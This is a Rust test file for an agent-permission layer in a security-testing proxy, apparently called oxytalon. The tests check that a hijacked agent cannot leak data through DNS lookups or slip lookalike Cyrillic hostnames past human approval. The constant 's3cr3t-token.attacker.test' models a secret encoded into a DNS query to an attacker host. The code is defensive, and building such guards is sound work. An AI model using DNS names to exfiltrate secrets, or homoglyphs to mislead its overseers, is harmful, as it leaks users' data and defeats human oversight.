//! An agent misled by a target's text must not get data out as a DNS name:
//! a query leaves before scope can be judged. The resolver here knows no
//! name (or only those given), so any lookup shows as a resolver error.

use std::collections::HashMap;
use std::net::IpAddr;
use std::path::Path;
use std::sync::Arc;

use oxytalon_core::agent::{Action, Approval, Outcome, Performed, PolicyMode};
use oxytalon_core::import::ImportSpec;
use oxytalon_core::replay::{ReplaySendOptions, ReplaySource};
use oxytalon_core::{Engine, SystemScopeSource};
use oxytalon_model::scope::SystemScope;
use oxytalon_model::{ErrorCode, Origin};
use oxytalon_net::{Resolution, Resolver};
use oxytalon_store::Store;

/// What a hijacked agent would ask about.
const LEAK: &str = "s3cr3t-token.attacker.test";
const BY_ADDRESS: &str = r#"{"allow":[{"cidr":"8.8.8.0/24"}]}"#;
const BY_NAME: &str = r#"{"allow":[{"host":"app.test"},{"host":"*.lab.test"}]}"#;

fn me() -> Origin {
    Origin::User("tester".into())
}

fn agent() -> Origin {
    Origin::Agent("bot".into())
}

fn engine(dir: &Path, scope: &str, names: &[&str], mode: PolicyMode) -> Arc<Engine> {
    drop(Store::create(dir).unwrap());
    // A public address: nothing here connects to it.
    let address: Vec<IpAddr> = vec!["8.8.8.8".parse().unwrap()];
    let names: HashMap<_, _> = names
        .iter()
        .map(|n| (n.to_string(), address.clone()))
        .collect();
    let e = Engine::open(
        dir,
        SystemScopeSource::Fixed(SystemScope::Absent),
        Resolver::Static(names),
        "test",
    )
    .unwrap();
    e.new_engagement(&me(), "lab", serde_json::from_str(scope).unwrap())
        .unwrap();
    e.set_agent_policy(&me(), Some(mode), Some(1000)).unwrap();
    e
}

fn pending(p: Performed) -> Approval {
    match p {
        Performed::Pending(a) => a,
        Performed::Done(o) => panic!("ran without approval: {o:?}"),
    }
}

fn checked(p: Performed) -> Resolution {
    match p {
        Performed::Done(Outcome::ScopeChecked(r)) => *r,
        other => panic!("not answered: {other:?}"),
    }
}

/// The send of a new replay session.
fn send(e: &Engine, source: ReplaySource) -> Action {
    let s = e.create_replay_session(&agent(), None, source).unwrap();
    Action::ReplaySend {
        session: s.id.to_string(),
        opts: ReplaySendOptions {
            update_content_length: false,
            timeout: None,
            max_bytes: 0,
            session: None,
            settings: None,
            transform: false,
        },
        snapshot: None,
    }
}

fn to(host: &str) -> ReplaySource {
    ReplaySource::Raw {
        url: format!("http://{host}:9/"),
        request: format!("GET / HTTP/1.1\r\nHost: {host}\r\n\r\n").into_bytes(),
        sni: None,
        http_version: None,
    }
}

#[tokio::test]
async fn a_new_name_is_never_looked_up_unasked() {
    for mode in [PolicyMode::Ask, PolicyMode::Auto] {
        let dir = tempfile::tempdir().unwrap();
        let e = engine(dir.path(), BY_ADDRESS, &[LEAK], mode);
        let a = pending(e.check_as_agent(&agent(), LEAK, 80, None).await.unwrap());
        assert_eq!(a.action, "scope.check");
        assert!(a.summary.contains(LEAK), "{}", a.summary);
        // A send to it is held too, also in auto, and says why.
        let a2 = pending(e.perform(&agent(), send(&e, to(LEAK))).await.unwrap());
        assert!(a2.summary.contains("new to this project"), "{}", a2.summary);

        // A person's yes looks it up, and the name is known from then on.
        e.approve(&me(), a.id).await.unwrap();
        let r = checked(e.check_as_agent(&agent(), LEAK, 80, None).await.unwrap());
        assert!(r.any_allowed());
        // Another name below the same domain is as new as before.
        pending(
            e.check_as_agent(&agent(), &format!("x.{LEAK}"), 80, None)
                .await
                .unwrap(),
        );
    }
}

#[tokio::test]
async fn letters_that_pass_for_others_are_named_before_a_person_approves() {
    let dir = tempfile::tempdir().unwrap();
    let e = engine(dir.path(), BY_NAME, &["app.test"], PolicyMode::Ask);
    let request = |to: &str| ReplaySource::Raw {
        url: "http://app.test:9/".into(),
        request: format!("GET /?next=https://{to}/ HTTP/1.1\r\nHost: app.test\r\n\r\n").into(),
        sni: None,
        http_version: None,
    };
    let odd = send(&e, request("sh\u{43e}p.test"));
    let a = pending(e.perform(&agent(), odd).await.unwrap());
    let front = r"LETTERS OF ANOTHER ALPHABET in sh\u{43e}p: ";
    assert!(a.summary.starts_with(front), "{}", a.summary);
    let plain = send(&e, request("shop.test"));
    let a = pending(e.perform(&agent(), plain).await.unwrap());
    assert!(!a.summary.contains("ALPHABET"), "{}", a.summary);
}

#[tokio::test]
async fn a_name_the_rules_refuse_is_answered_without_a_lookup() {
    for mode in [PolicyMode::Ask, PolicyMode::Auto] {
        let dir = tempfile::tempdir().unwrap();
        let e = engine(dir.path(), BY_NAME, &["app.test", "a.lab.test"], mode);
        let r = checked(e.check_as_agent(&agent(), LEAK, 80, None).await.unwrap());
        assert!(!r.any_allowed() && r.addresses.is_empty());
        assert!(r.not_looked_up.unwrap().contains("no allow rule"));
        let err = e.perform(&agent(), send(&e, to(LEAK))).await.unwrap_err();
        assert_eq!(err.code, ErrorCode::OutOfScope);
        assert!(err.message.contains("not looked up"), "{}", err.message);
        assert!(e.approvals(true).is_empty());

        // A name in the rules is known.
        assert!(
            checked(
                e.check_as_agent(&agent(), "APP.test.", 80, None)
                    .await
                    .unwrap()
            )
            .any_allowed()
        );
        // Below a wildcard the policy decides.
        let p = e
            .check_as_agent(&agent(), "a.lab.test", 80, None)
            .await
            .unwrap();
        match mode {
            PolicyMode::Ask => drop(pending(p)),
            PolicyMode::Auto => assert!(checked(p).any_allowed()),
        }
    }
}

#[tokio::test]
async fn an_agents_import_neither_looks_names_up_nor_makes_them_known() {
    let dir = tempfile::tempdir().unwrap();
    let e = engine(dir.path(), BY_ADDRESS, &[], PolicyMode::Auto);
    let spec = |dry_run| {
        ImportSpec {
        data: format!(
            r#"{{"openapi":"3.0.3","info":{{"title":"x","version":"1"}},"servers":[{{"url":"http://{LEAK}/"}}],"paths":{{"/a":{{"get":{{"responses":{{}}}}}}}}}}"#
        )
        .into_bytes(),
        name: "x".into(),
        base_url: None,
        include_unsafe: false,
        dry_run,
        env: Vec::new(),
    }
    };
    for dry_run in [true, false] {
        let r = e.import_api(&agent(), spec(dry_run)).await.unwrap();
        assert!(
            r.out_of_scope[0].reason.contains("not looked up"),
            "{:?}",
            r.out_of_scope
        );
    }
    pending(e.check_as_agent(&agent(), LEAK, 80, None).await.unwrap());

    // An action that names only the flow is held for its host.
    let id = e.query_flows("", 10, None, false).unwrap().flows[0].id;
    let a = pending(
        e.perform(&agent(), send(&e, ReplaySource::Flow(id)))
            .await
            .unwrap(),
    );
    assert!(a.summary.contains(LEAK), "{}", a.summary);

    // And a send that nobody was asked about is stopped at the connector.
    let err = e
        .connector()
        .connect_as(&agent(), LEAK, 80)
        .await
        .unwrap_err();
    assert!(err.message.contains("not looked up"), "{}", err.message);

    // A person is not held up: the lookup is made (and fails here).
    let err = e.check(LEAK, 80, None).await.unwrap_err();
    assert!(!err.message.contains("not looked up"), "{}", err.message);
}
